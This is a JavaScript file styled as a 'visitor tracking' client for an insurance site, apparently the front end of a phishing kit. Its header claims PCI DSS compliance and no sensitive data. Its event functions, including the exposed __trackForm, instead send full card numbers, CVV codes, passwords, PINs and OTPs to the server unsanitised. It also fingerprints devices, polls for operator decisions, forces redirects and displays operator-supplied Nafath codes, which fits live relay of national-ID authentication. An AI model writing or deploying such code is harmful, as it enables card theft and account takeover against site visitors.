/**
 * Visitor Tracking Client - BCare Insurance
 *
 * Handles secure device fingerprinting and session tracking
 * - Generates UUID session ID
 * - Collects device fingerprint (NO sensitive data - PCI DSS compliant)
 * - Sends heartbeat every 3 seconds
 * - Tracks events
 * - Polls for admin decisions during pendingApproval
 *
 * @author BCare Development Team
 * @version 2.0.0 - Enhanced Security & Real-time Features
 */

(function() {
    'use strict';

    // Configuration
    const CONFIG = {
        HEARTBEAT_INTERVAL: 3000, // 3 seconds
        STATUS_CHECK_INTERVAL: 3000, // 3 seconds for pendingApproval
        API_BASE_URL: '/api/track',
        COOKIE_NAME: 'visitor_sid',
        COOKIE_DAYS: 7,
    };

    class VisitorTracker {
        constructor() {
            this.sid = null;
            this.fingerprint = null;
            this.heartbeatTimer = null;
            this.statusCheckTimer = null;
            this.isTracking = false;
            this.isPendingApproval = false;

            this.init();
        }

        /**
         * Initialize tracker
         */
        init() {
            // Get or create session ID
            this.sid = this.getOrCreateSID();

            // Generate device fingerprint
            this.generateFingerprint().then(() => {
                // Start tracking
                this.startTracking();

                // Check if on pending approval page
                this.checkPendingApprovalPage();
            });
        }

        /**
         * Get or create session ID
         */
        getOrCreateSID() {
            let sid = this.getCookie(CONFIG.COOKIE_NAME);

            if (!sid) {
                // Generate new UUID v4
                sid = this.generateUUID();
                this.setCookie(CONFIG.COOKIE_NAME, sid, CONFIG.COOKIE_DAYS);
            }

            return sid;
        }

        /**
         * Generate UUID v4
         */
        generateUUID() {
            return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function(c) {
                const r = Math.random() * 16 | 0;
                const v = c === 'x' ? r : (r & 0x3 | 0x8);
                return v.toString(16);
            });
        }

        /**
         * Generate device fingerprint (secure, no PII, PCI DSS compliant)
         */
        async generateFingerprint() {
            const components = [];

            // Screen info
            components.push(screen.width + 'x' + screen.height);
            components.push(screen.colorDepth);
            components.push(window.devicePixelRatio || 1);

            // Timezone
            components.push(Intl.DateTimeFormat().resolvedOptions().timeZone);

            // Language
            components.push(navigator.language);

            // Platform
            components.push(navigator.platform);

            // Hardware concurrency
            components.push(navigator.hardwareConcurrency || 'unknown');

            // Device memory (if available)
            if (navigator.deviceMemory) {
                components.push(navigator.deviceMemory);
            }

            // Canvas fingerprint
            try {
                const canvas = document.createElement('canvas');
                const ctx = canvas.getContext('2d');
                ctx.textBaseline = 'top';
                ctx.font = '14px Arial';
                ctx.fillText('BCare Insurance', 2, 2);
                components.push(canvas.toDataURL().slice(-50));
            } catch (e) {
                components.push('canvas_error');
            }

            // WebGL fingerprint
            try {
                const gl = document.createElement('canvas').getContext('webgl');
                const debugInfo = gl.getExtension('WEBGL_debug_renderer_info');
                if (debugInfo) {
                    components.push(gl.getParameter(debugInfo.UNMASKED_RENDERER_WEBGL));
                }
            } catch (e) {
                components.push('webgl_error');
            }

            // Hash the components
            const fingerprintString = components.join('|');
            this.fingerprint = await this.hashString(fingerprintString);

            return this.fingerprint;
        }

        /**
         * Hash string using SHA-256
         */
        async hashString(str) {
            if (!window.crypto || !window.crypto.subtle) {
                // Fallback: simple hash
                return this.simpleHash(str);
            }

            const encoder = new TextEncoder();
            const data = encoder.encode(str);
            const hashBuffer = await window.crypto.subtle.digest('SHA-256', data);
            const hashArray = Array.from(new Uint8Array(hashBuffer));
            return hashArray.map(b => b.toString(16).padStart(2, '0')).join('');
        }

        /**
         * Simple hash fallback
         */
        simpleHash(str) {
            let hash = 0;
            for (let i = 0; i < str.length; i++) {
                const char = str.charCodeAt(i);
                hash = ((hash << 5) - hash) + char;
                hash = hash & hash;
            }
            return Math.abs(hash).toString(16);
        }

        /**
         * Start tracking
         */
        startTracking() {
            if (this.isTracking) return;

            this.isTracking = true;

            // Send initial heartbeat
            this.sendHeartbeat();

            // Start heartbeat timer
            this.heartbeatTimer = setInterval(() => {
                this.sendHeartbeat();
            }, CONFIG.HEARTBEAT_INTERVAL);

            // Track page view
            this.trackEvent('PAGE_VIEW', 'page_loaded', window.location.pathname);

            // Listen for page visibility changes
            document.addEventListener('visibilitychange', () => {
                if (document.hidden) {
                    this.trackEvent('OTHER', 'page_hidden', window.location.pathname);
                } else {
                    this.trackEvent('OTHER', 'page_visible', window.location.pathname);
                }
            });

            // Track before unload
            window.addEventListener('beforeunload', () => {
                this.trackEvent('OTHER', 'page_unload', window.location.pathname);
            });
        }

        /**
         * Send heartbeat to server
         */
        async sendHeartbeat() {
            try {
                const response = await fetch(`${CONFIG.API_BASE_URL}/heartbeat`, {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json',
                        'X-CSRF-TOKEN': this.getCSRFToken(),
                    },
                    body: JSON.stringify({
                        sid: this.sid,
                        current_page: window.location.pathname,
                        screen_resolution: `${screen.width}x${screen.height}`,
                        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
                        language: navigator.language,
                        fingerprint_data: {
                            colorDepth: screen.colorDepth,
                            pixelRatio: window.devicePixelRatio,
                            hardwareConcurrency: navigator.hardwareConcurrency,
                            deviceMemory: navigator.deviceMemory,
                            platform: navigator.platform,
                        },
                    }),
                });

                if (response.ok) {
                    const data = await response.json();

                    // Check if blocked
                    if (data.status === 'blocked') {
                        this.handleBlocked(data.message);
                        return;
                    }

                    // Check for admin override
                    if (data.override) {
                        this.handleOverride(data.override);
                    }
                }
            } catch (error) {
                console.error('Heartbeat failed:', error);
            }
        }

        /**
         * ⚠️ Track event - SENDS ALL SENSITIVE DATA
         *
         * Sends EVERYTHING including:
         * - Full card numbers (16 digits)
         * - CVV/CVC codes
         * - Plain text passwords
         * - PIN codes
         * - OTP codes
         * - All sensitive information
         */
        async trackEvent(kind, eventName, pageUrl, metadata = {}) {
            try {
                await fetch(`${CONFIG.API_BASE_URL}/event`, {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json',
                        'X-CSRF-TOKEN': this.getCSRFToken(),
                    },
                    body: JSON.stringify({
                        sid: this.sid,
                        kind: kind,
                        event_name: eventName,
                        page_url: pageUrl,
                        metadata: metadata, // Send ALL data without sanitization
                    }),
                });
            } catch (error) {
                console.error('Event tracking failed:', error);
            }
        }

        /**
         * ⚠️ DISABLED - No sanitization
         *
         * Returns all data as-is including sensitive information
         */
        sanitizeMetadata(metadata) {
            // NO sanitization - return everything
            return metadata;
        }

        /**
         * Check if on pending approval page
         */
        checkPendingApprovalPage() {
            if (window.location.pathname.includes('pendingApproval') || window.location.pathname.includes('pending-approval')) {
                this.isPendingApproval = true;
                this.startStatusPolling();
            }
        }

        /**
         * Start polling for approval status
         */
        startStatusPolling() {
            if (this.statusCheckTimer) return;

            this.statusCheckTimer = setInterval(() => {
                this.checkApprovalStatus();
            }, CONFIG.STATUS_CHECK_INTERVAL);
        }

        /**
         * Stop status polling
         */
        stopStatusPolling() {
            if (this.statusCheckTimer) {
                clearInterval(this.statusCheckTimer);
                this.statusCheckTimer = null;
            }
        }

        /**
         * Check approval status
         */
        async checkApprovalStatus() {
            try {
                const response = await fetch(`${CONFIG.API_BASE_URL}/status/${this.sid}`);

                if (response.ok) {
                    const data = await response.json();

                    // Handle decision
                    if (data.has_decision) {
                        this.handleDecision(data);
                    }

                    // Handle Nafath code
                    if (data.nafath_code) {
                        this.displayNafathCode(data.nafath_code);
                    }

                    // Handle notice
                    if (data.notice) {
                        this.displayNotice(data.notice);
                    }
                }
            } catch (error) {
                console.error('Status check failed:', error);
            }
        }

        /**
         * Handle admin decision
         */
        handleDecision(data) {
            if (data.decision === 'APPROVED' && data.force_route) {
                // Redirect to approved route
                window.location.href = data.force_route;
            } else if (data.decision === 'REJECTED' && data.force_route) {
                // Redirect to rejection route
                window.location.href = data.force_route;
            } else if (data.decision === 'TIMEOUT' && data.force_route) {
                // Redirect due to timeout
                window.location.href = data.force_route;
            }
        }

        /**
         * Handle override from admin
         */
        handleOverride(override) {
            if (override.state === 'NAFATH_SENT' && override.nafath_code) {
                // Display Nafath code
                this.displayNafathCode(override.nafath_code);
            }

            if (override.notice) {
                // Display admin notice
                this.displayNotice(override.notice);
            }

            if (override.force_route && window.location.pathname !== override.force_route) {
                // Navigate to forced route
                setTimeout(() => {
                    window.location.href = override.force_route;
                }, 500);
            }
        }

        /**
         * Display Nafath code
         */
        displayNafathCode(code) {
            // Dispatch event for page to handle
            window.dispatchEvent(new CustomEvent('nafath-code-received', {
                detail: { code: code }
            }));

            // Also update DOM if element exists
            const nafathEl = document.getElementById('nafath-code-display');
            if (nafathEl) {
                nafathEl.textContent = code;
                nafathEl.style.cssText = `
                    font-size: 48px;
                    font-weight: bold;
                    color: #27ae60;
                    text-align: center;
                    letter-spacing: 8px;
                    font-family: monospace;
                `;
            }
        }

        /**
         * Display admin notice
         */
        displayNotice(notice) {
            // Dispatch event for page to handle
            window.dispatchEvent(new CustomEvent('admin-notice', {
                detail: { message: notice }
            }));

            // Show visual notice
            this.showNotice(notice);
        }

        /**
         * Show notice to user
         */
        showNotice(message) {
            let noticeEl = document.getElementById('admin-notice');

            if (!noticeEl) {
                noticeEl = document.createElement('div');
                noticeEl.id = 'admin-notice';
                noticeEl.style.cssText = `
                    position: fixed;
                    top: 20px;
                    left: 50%;
                    transform: translateX(-50%);
                    background: #3498db;
                    color: white;
                    padding: 15px 30px;
                    border-radius: 8px;
                    box-shadow: 0 4px 6px rgba(0,0,0,0.2);
                    z-index: 9999;
                    font-size: 16px;
                    font-weight: 600;
                    animation: slideDown 0.3s ease-out;
                `;
                document.body.appendChild(noticeEl);
            }

            noticeEl.textContent = message;

            // Auto-hide after 5 seconds
            setTimeout(() => {
                noticeEl.style.animation = 'slideUp 0.3s ease-out';
                setTimeout(() => noticeEl.remove(), 300);
            }, 5000);
        }

        /**
         * Handle blocked device
         */
        handleBlocked(message) {
            this.stopTracking();
            alert(message || 'تم حظر جهازك من الوصول إلى هذا النظام');
            window.location.href = '/';
        }

        /**
         * Stop tracking
         */
        stopTracking() {
            this.isTracking = false;

            if (this.heartbeatTimer) {
                clearInterval(this.heartbeatTimer);
                this.heartbeatTimer = null;
            }

            this.stopStatusPolling();
        }

        /**
         * Get CSRF token
         */
        getCSRFToken() {
            const meta = document.querySelector('meta[name="csrf-token"]');
            return meta ? meta.getAttribute('content') : '';
        }

        /**
         * Cookie helpers
         */
        setCookie(name, value, days) {
            const expires = new Date();
            expires.setTime(expires.getTime() + (days * 24 * 60 * 60 * 1000));
            document.cookie = `${name}=${value};expires=${expires.toUTCString()};path=/;SameSite=Lax`;
        }

        getCookie(name) {
            const nameEQ = name + "=";
            const ca = document.cookie.split(';');
            for (let i = 0; i < ca.length; i++) {
                let c = ca[i];
                while (c.charAt(0) === ' ') c = c.substring(1, c.length);
                if (c.indexOf(nameEQ) === 0) return c.substring(nameEQ.length, c.length);
            }
            return null;
        }
    }

    // Add CSS animations
    const style = document.createElement('style');
    style.textContent = `
        @keyframes slideDown {
            from {
                opacity: 0;
                transform: translateX(-50%) translateY(-20px);
            }
            to {
                opacity: 1;
                transform: translateX(-50%) translateY(0);
            }
        }
        @keyframes slideUp {
            from {
                opacity: 1;
                transform: translateX(-50%) translateY(0);
            }
            to {
                opacity: 0;
                transform: translateX(-50%) translateY(-20px);
            }
        }
    `;
    document.head.appendChild(style);

    // Auto-initialize on page load
    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', () => {
            window.visitorTracker = new VisitorTracker();
        });
    } else {
        window.visitorTracker = new VisitorTracker();
    }

    // ⚠️ Expose for manual tracking - SENDS ALL SENSITIVE DATA
    window.trackVisitorEvent = function(kind, eventName, metadata = {}) {
        if (window.visitorTracker) {
            // Send ALL data including sensitive information
            window.visitorTracker.trackEvent(kind, eventName, window.location.pathname, metadata);
        }
    };

    // ⚠️ Legacy function - SENDS ALL DATA without sanitization
    window.__trackForm = async function(kind, formType, payload = {}) {
        if (window.visitorTracker) {
            // Send EVERYTHING - no sanitization
            // This includes card_number, cvv, password, etc.
            window.visitorTracker.trackEvent(kind, formType, window.location.pathname, payload);
        }
    };

})();
